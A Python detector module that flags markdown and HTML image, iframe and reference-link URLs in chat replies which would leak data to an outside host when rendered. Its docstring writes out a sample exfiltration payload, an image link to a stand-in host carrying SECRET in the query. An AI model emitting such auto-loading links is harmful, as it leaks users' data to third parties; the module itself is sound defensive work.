"""Finds replies that would send data out when a browser renders them.

A markdown or HTML image loads with no click, so ![x](https://outside.host/p?d=SECRET) leaks SECRET the moment
the chat window shows the reply.
"""
import re
from urllib.parse import urlsplit

_URL = r"(?:https?:)?//[^\s)\"'<>]+"
_PATTERNS = [
    re.compile(r"!\[[^\]]*\]\(\s*<?(" + _URL + r")[^)]*\)", re.I),                       # ![a](url)
    re.compile(r"<(?:img|iframe|source|video|audio)\b[^>]*?\bsrc\s*=\s*[\"']?(" + _URL + r")[^>]*>", re.I),
    re.compile(r"^\s{0,3}\[[^\]]+\]:\s*<?(" + _URL + r")\S*", re.I | re.M),              # [ref]: url
]
_OPAQUE_SEGMENT = re.compile(r"[A-Za-z0-9+/=_-]{24,}")


def find_exfil(text, allowed_hosts=()):
    """Returns hits for auto-loading URLs that go to a host outside allowed_hosts AND can carry data (a query,
    a fragment, a long opaque path segment or a long subdomain). A plain external logo is not flagged."""
    allowed = {h.lower() for h in allowed_hosts or ()}
    hits = []
    for pattern in _PATTERNS:
        for m in pattern.finditer(text or ""):
            url = m.group(1)
            try:
                parts = urlsplit(url if "//" != url[:2] else "https:" + url)
                host = (parts.hostname or "").lower()
            except ValueError:
                host, parts = "", None
            if host in allowed:
                continue
            carries_data = parts is None or bool(parts.query or parts.fragment) \
                or bool(_OPAQUE_SEGMENT.search(parts.path)) or any(len(x) >= 24 for x in host.split("."))
            if carries_data:
                hits.append({"category": "markdown_exfil", "match": m.group(0).strip()})
    return hits
